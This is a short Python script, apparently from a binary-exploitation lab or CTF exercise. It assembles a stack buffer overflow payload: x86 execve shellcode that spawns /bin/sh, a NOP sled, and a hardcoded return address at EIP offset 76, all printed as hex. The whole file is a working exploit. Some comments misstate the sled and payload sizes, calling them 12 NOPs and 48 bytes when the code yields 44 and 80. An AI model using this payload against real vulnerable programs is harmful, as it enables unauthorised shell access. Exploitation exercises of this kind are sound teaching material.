import struct
import sys

# 32 octets exacts (3 octets sub esp + 25 octets execve + 4 NOPs)
shellcode = (
    b"\x83\xec\x40"                  # sub esp, 0x40
    b"\x31\xc0\x50\x68\x2f\x2f\x73\x68"
    b"\x68\x2f\x62\x69\x6e\x89\xe3\x50"
    b"\x53\x89\xe1\x31\xd2\xb0\x0b\xcd\x80"
    b"\x90\x90\x90\x90"
)

offset_eip = 76
nop_sled = b"\x90" * (offset_eip - len(shellcode)) # 12 NOPs

str_addr = 0xffffdd60 + 8
adresse_final = struct.pack("<I", str_addr)

payload = nop_sled + shellcode + adresse_final # 48 octets exacts, sans \n ni print()

# print("payload " + str(len(payload)))
# print("nop " + str(len(nop_sled)))
# print("shellcode " + str(len(shellcode)))

#sys.stdout.buffer.write(payload)

print(f"str_addr = 0x{str_addr:08x}")
print(f"adresse_final = {adresse_final.hex()}")

for i in range(0, len(payload), 16):
    print(" ".join(f"{b:02x}" for b in payload[i:i+16]))
